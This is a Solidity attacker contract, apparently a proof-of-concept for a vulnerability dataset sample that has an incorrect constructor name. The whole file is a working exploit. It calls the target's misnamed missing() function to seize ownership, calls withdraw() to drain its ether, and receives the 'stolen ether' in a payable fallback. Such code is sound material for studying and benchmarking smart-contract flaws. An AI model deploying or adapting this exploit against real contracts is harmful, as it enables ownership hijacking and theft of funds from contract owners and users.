pragma solidity ^0.4.24;

import "../dataset/access_control/incorrect_constructor_name2.sol";

contract Attacker {
    Missing public target;

    constructor(address _target) public {
        target = Missing(_target);
    }

    // Exploit: the "constructor" missing() is just a public function,
    // so anyone can call it to hijack ownership, then drain funds.
    function attack() public {
        // low-level call so this compiles even if missing() is renamed in a fix
        require(address(target).call(bytes4(keccak256("missing()"))));
        target.withdraw();
    }

    // receive the stolen ether
    function () public payable {}

    function balance() public view returns (uint) {
        return address(this).balance;
    }
}
